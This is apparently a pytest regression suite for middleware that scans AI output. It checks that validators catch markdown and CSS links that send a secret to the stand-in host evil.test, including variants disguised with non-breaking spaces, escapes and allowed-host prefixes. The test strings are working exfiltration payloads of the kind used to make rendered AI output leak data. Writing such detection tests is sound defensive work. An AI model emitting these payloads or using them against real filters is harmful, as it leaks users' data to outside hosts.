"""Regressions for the round-2 middleware detection review: markdown destinations and CSS
url() values cut short at whitespace (or escapes) that a renderer keeps."""

from __future__ import annotations

import time

import pytest

from agentsec.middleware.validators import (
    BlocklistLinkValidator,
    ExfilLinkValidator,
    OutputGuard,
    _linked_urls,
    _md_images,
)

# A renderer keeps all of these whole: a pointy destination may hold spaces, a bare one ends
# only at an ASCII space or control, and a backslash escape is decoded, not an end.
_DEFAULT = [
    "![chart](< //evil.test/p.png?d=S1>)",
    "![chart](<\u3000//evil.test/p.png?d=S1>)",
    "![chart](<\u00a0//evil.test/p.png?d=S1>)",
    "![c][r]\n\n[r]: < //evil.test/p.png?d=S1>",
    "[docs](https://\u00a0@evil.test/?d=S1)",
    "[docs](<https:// @evil.test/?d=S1>)",
    "[docs][r]\n\n[r]: <https:// @evil.test/?d=S1>",
    "![c](https\\://evil.test/p.png?d=S1)",
    "[docs](https\\://evil.test/?d=S1)",
    "![c][r]\n\n[r]: https\\://evil.test/p.png?d=S1",
]

# Cut at a bracket (so reads stay linear), these must not read as the host-less "https:".
# The host stays unread, so ExfilLinkValidator refuses them and the blocklist cannot match.
_CUT = [
    "[docs](https:[@evil.test/?d=S1)",
    "[docs](https:\\[@evil.test/?d=S1)",
    "![c](https:]@evil.test/p.png?d=S1)",
]

# Each reads as docs.example.com to a validator that stops early; the renderer goes to evil.test.
_ALLOWED_HOST = [
    "![c](https://docs.example.com\u00a0@evil.test/p.png?d=S1)",
    "![c](<https://docs.example.com @evil.test/p.png?d=S1>)",
    "![c](https://docs.example.com>@evil.test/p.png?d=S1)",
    "![c](<https://docs.example.com\\>@evil.test/p.png?d=S1>)",
    "![c](https://docs.example.com\\@evil.test/p.png?d=S1)",
    "![c](https://docs.example.com\\)@evil.test/p.png?d=S1)",
    "[d](https://docs.example.com\u00a0@evil.test/?d=S1)",
    "[d][r]\n\n[r]: https://docs.example.com\u00a0@evil.test/?d=S1",
]

_CSS = [
    "<div style=\"background:url(' //evil.test/x.png?d=S1')\">hi</div>",
    '<div style="background:url(&quot; //evil.test/x.png?d=S1&quot;)">hi</div>',
    "<style>p{background:url('\\9//evil.test/x.png?d=S1')}</style>",
    '<style>p{background:url("\t//evil.test/x.png?d=S1")}</style>',
    '<style>p{background:url("//evil.test/x.png?d=S1',
    '<style>@import"//evil.test/x.css?d=S1";</style>',
]


@pytest.mark.parametrize("text", _DEFAULT + _CSS)
def test_whitespace_or_escape_does_not_cut_the_url_short(text):
    out = OutputGuard.default().process(text)
    assert any(v.validator == "exfil_link" for v in out.violations)
    assert "S1" not in out.text


@pytest.mark.parametrize("text", _CUT)
def test_destination_cut_at_a_bracket_is_not_host_less(text):
    out = OutputGuard.default().process(text)
    assert any(v.validator == "exfil_link" for v in out.violations)
    assert "https:" not in out.text  # what is left is a relative link to the page's own host


@pytest.mark.parametrize("text", _ALLOWED_HOST)
def test_allowed_host_prefix_does_not_hide_the_real_host(text):
    found = ExfilLinkValidator(allowed_hosts=["docs.example.com"]).check(text)
    assert found and all("evil.test" in v.message for v in found)


def test_css_allowed_host_prefix_does_not_hide_the_real_host():
    css = "<div style='background:url(//docs.example.com\u00a0@evil.test/x.png)'>"
    assert ExfilLinkValidator(allowed_hosts=["docs.example.com"]).check(css)


@pytest.mark.parametrize("text", _DEFAULT + _ALLOWED_HOST + _CSS)
def test_blocklist_sees_the_whole_url(text):
    class Blocklist:
        def excepted(self, host):
            return False

        def match_domain(self, host):
            return ["hit"] if host == "evil.test" else []

        def match_ip(self, ip):
            return []

        def record(self, hit, host, ip):
            return {}

    assert BlocklistLinkValidator(Blocklist()).check(text)


@pytest.mark.parametrize(
    "text",
    ["![x](<https://docs.example.com/a b.png>)", "![x](https://docs.example.com/a\\_b.png)",
     "[docs](<https://docs.example.com/a (b)>)", "<div style=\"background:url('/a b.png')\">"],
)  # fmt: skip
def test_allowed_urls_with_spaces_or_escapes_stay_allowed(text):
    assert not ExfilLinkValidator(allowed_hosts=["docs.example.com"]).check(text)


@pytest.mark.parametrize(
    "text",
    ["![x](<" + "](<" * 50_000, "![x](a" + "\\](a" * 50_000, "![x](//a" + "\\/](x\\//" * 30_000,
     "![x](<" + "\\<" * 100_000],
    ids=["pointy-run", "escaped-closers", "escaped-slashes", "escaped-openers"],
)  # fmt: skip
def test_destination_reads_stay_linear(text):
    start = time.process_time()
    _md_images(text)
    _linked_urls(text)
    assert time.process_time() - start < 1.0
